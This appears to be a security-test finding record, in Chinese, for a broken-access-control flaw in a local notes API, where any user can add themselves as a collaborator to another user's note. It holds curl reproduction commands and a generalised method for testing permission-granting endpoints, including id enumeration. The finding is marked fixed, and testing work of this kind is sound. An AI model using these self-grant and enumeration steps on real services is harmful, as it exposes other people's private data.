# VULN-017 协作者接口不校验所有权 → 任意用户自助读取任意笔记

- type: Broken-Access-Control / IDOR / Privilege-Grant
- discovered_round: 5
- severity: high
- endpoint: POST /api/notes/:id/collaborators
- repro:
  ```bash
  # victim(id=3) note id=1；mallory(id=2) 起初 403
  curl -s -o /dev/null -w "%{http_code}\n" http://localhost:3000/api/notes/1 -H "Authorization: Bearer $MAL"  # 403
  curl -s -X POST http://localhost:3000/api/notes/1/collaborators -H 'Content-Type: application/json' \
    -H "Authorization: Bearer $MAL" -d '{"username":"mallory"}'   # 201 {"note":1,"collaborators":[2]}
  curl -s http://localhost:3000/api/notes/1 -H "Authorization: Bearer $MAL"   # 现在可读 victim 私密笔记
  ```
- evidence: 自助添加后 mallory 读到 `{"userId":3,"title":"vic-secret","body":"nuclear_codes_9981"}`；bob 同样能自助添加（201）；note 9999→404（只校验 note 存在，不校验调用者所有权）。协作权限为只读：协作者 PUT/DELETE/下载附件均 403。
- root_cause_guess: add-collaborator 只查 note 是否存在，未校验 `note.userId === req.user.id`（应仅所有者可加人）；读权限判定则把协作者纳入放行。
- attack_prompt: 任何「授予他人访问权」的操作（加协作者/成员/共享/分配角色/邀请），核心问句：执行授予的调用者是否必须是资源所有者/管理员？测法：A 建私有资源，无关账号 B 对该资源 id 调用「把 B 自己加进去」，成功且随后能访问即越权授予。分别验证加入后的读/写/删/子资源（附件）四个动作边界，写清真实爆炸半径；资源 id 自增时叠加枚举=全量。
- status: fixed-in-round-6 (regression-verified by attacker: non-owner self-add -> 403; owner can still add collaborators)
